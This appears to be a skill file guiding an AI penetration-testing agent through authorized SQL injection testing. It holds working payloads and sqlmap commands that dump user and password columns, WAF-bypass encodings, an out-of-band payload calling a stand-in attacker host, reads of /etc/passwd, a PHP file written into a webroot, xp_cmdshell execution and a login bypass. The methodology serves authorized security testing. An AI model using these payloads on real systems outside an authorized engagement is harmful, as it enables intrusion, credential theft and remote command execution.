---
name: sqli
description: "Invoke skill when the engagement authorizes SQL injection testing: parameter and injection-point discovery, error/boolean/time/UNION/OOB technique selection, DBMS fingerprinting, WAF and filter bypass, second-order and ORM sinks, and data extraction up to file read and stacked queries."
---

# SQL Injection

Companion to `api-security`. Standing finding quality gates apply — an injection is only real once you have extracted data the application did not intend to return, not when a quote broke the page.

## Boundaries

- Read before write. `SELECT`-only extraction first; `INSERT`/`UPDATE`/`DELETE` only when the finding needs it, and only on rows you can identify again.
- `--dump` a whole table only when the table is small or the goal names it. Prefer `--dump -T users -C user,password` over a full schema dump.
- Stacked queries and `xp_cmdshell`/`COPY ... FROM PROGRAM` are in bounds only when the engagement covers command execution.
- Time-based payloads cost wall clock. Cap `--time-sec` at 3 and never run a time-based sweep against a host with a mutation lease held by another worker.

## Phase 1: find the sink

Every parameter that reaches a query is a candidate, in this order of likelihood:

- Numeric-looking: `id=`, `uid=`, `pid=`, `page=`, `offset=`, `limit=`, `year=`, `cat=`
- Sort/filter/order: `sort=`, `order=`, `orderby=`, `dir=`, `filter=`, `where=`, `col=`
- Search: `q=`, `s=`, `search=`, `keyword=`, `name=`
- Auth: `user=`, `email=`, `login=`, `token=` (second-order: stored then used in a query elsewhere)
- Headers and cookies: `X-Forwarded-For` (logged into an audit table), `User-Agent`, session cookies, `Referer`
- JSON body values, GraphQL arguments, and any `?id[]=` array form

A parameter that changes the result set shape (row count, ordering, total) is a stronger candidate than one that only changes the body text.

## Phase 2: classify the injection

Send a single quote, then a balanced pair, and compare against the baseline:

```bash
curl -s "https://host/item?id=1'"    -o /tmp/a
curl -s "https://host/item?id=1''"   -o /tmp/b
curl -s "https://host/item?id=1"     -o /tmp/c
diff <(wc -c </tmp/a) <(wc -c </tmp/c)   # error page = size jump
```

- **Error-based**: DBMS error text in the response. Fastest path — read the message, it names the DBMS and often the query.
- **Boolean**: `AND 1=1` vs `AND 1=2` changes the body. Confirm with three pairs before trusting it.
- **Time**: `AND SLEEP(3)` / `AND pg_sleep(3)` / `AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)`. Use when the body is identical either way.
- **UNION**: only after you know the column count (`ORDER BY n` until it errors, or `UNION SELECT 1,2,3` widening).
- **OOB**: `LOAD_FILE('\\\\attacker\\x')` (MySQL/Windows), `UTL_HTTP` (Oracle), `xp_dirtree` (MSSQL). Use when blind and time-based is blocked.

## Phase 3: fingerprint the DBMS

The error text or the working syntax tells you. Do not guess:

| Signal | DBMS |
|---|---|
| `You have an error in your SQL syntax` | MySQL/MariaDB |
| `unterminated quoted string` / `syntax error at or near` | PostgreSQL |
| `ORA-00933` / `ORA-01756` | Oracle |
| `Unclosed quotation mark` / `Incorrect syntax near` | MSSQL |
| `SQLite3::query` / `no such column` | SQLite |

Version read: `@@version` (MySQL/MSSQL), `version()` (Postgres), `v$version` (Oracle), `sqlite_version()` (SQLite).

## Phase 4: bypass filters and WAFs

- Case and comment noise: `SeLeCt`, `/**/`, `/*!50000SELECT*/`, `--` vs `#` vs `;%00`
- Whitespace: `%09`, `%0a`, `%0c`, `+`, `/**/`
- Keyword split: `UN/**/ION`, `SEL/**/ECT`
- Encoding: URL, double-URL, unicode, hex literals `0x41424344`
- Alternative operators: `&&`/`||`, `BETWEEN`, `LIKE`, `REGEXP`, `IN`
- `sqlmap --tamper` for the mechanical part: `space2comment`, `between`, `charencode`, `randomcase`. Chain at most two tampers; more slows the run without helping.

## Phase 5: extract

```bash
# confirm and enumerate in one pass
sqlmap -u "https://host/item?id=1" --batch --level=3 --risk=2 --dbs

# targeted extraction once the DB is known
sqlmap -u "https://host/item?id=1" --batch -D appdb --tables
sqlmap -u "https://host/item?id=1" --batch -D appdb -T users -C user,password --dump

# POST / JSON / cookie / header sinks
sqlmap -u "https://host/login" --data "user=a&pass=b" --batch -p user
sqlmap -u "https://host/api" --data '{"id":1}' --headers "Content-Type: application/json" --batch
sqlmap -u "https://host/" --cookie "sid=abc" -p sid --batch
```

Manual UNION extraction when sqlmap is blocked: `UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -`.

## Phase 6: escalate the impact

- File read: `LOAD_FILE('/etc/passwd')`, `pg_read_file('/etc/passwd')`
- File write: `INTO OUTFILE '/var/www/html/s.php'` (needs `FILE` priv and a writable webroot)
- Stacked: `; EXEC xp_cmdshell 'whoami'` (MSSQL, needs it enabled)
- Auth bypass: `' OR 1=1-- -` in a login form — prove it returns a session, not just a redirect
- Second-order: register a user named `admin'-- -`, then trigger the query that reuses it

## Completion self-check

- [ ] The DBMS is named from a real signal, not assumed
- [ ] Extraction shows actual rows, with the count and the query that produced them
- [ ] The injection point is stated as method + path + parameter + payload
- [ ] The impact is measured (rows returned, files read, commands run), not asserted
- [ ] A negative result names the technique classes tried and the filter that stopped each

## Worker checklist

- [ ] Baseline response saved before the first payload; every later comparison is against it
- [ ] `--batch` on every sqlmap call — it never waits for a prompt
- [ ] `--time-sec 3` and `--threads 4` on blind runs; no unbounded `--level=5 --risk=3` sweep
- [ ] Output to a file (`-o`/`--output-dir`) and grep it; do not paste a 2000-line dump into the fact
- [ ] One fact per injection point, with the payload and the proving response line in the evidence
- [ ] `report_finding` only after data actually came back; a syntax error alone is an inferred fact

## Penetration testing checklist

- [ ] Every parameter class probed: query, body, JSON, cookie, header, path segment
- [ ] All five technique classes attempted before calling a point clean
- [ ] DBMS fingerprinted and version read
- [ ] Filter/WAF bypass attempted with at least three distinct encodings
- [ ] Extraction limited to the tables the goal needs
- [ ] Impact escalated as far as the engagement allows (file read/write, stacked, auth bypass)
- [ ] Second-order sink checked wherever input is stored and reused
- [ ] Evidence carries request, response, and row count
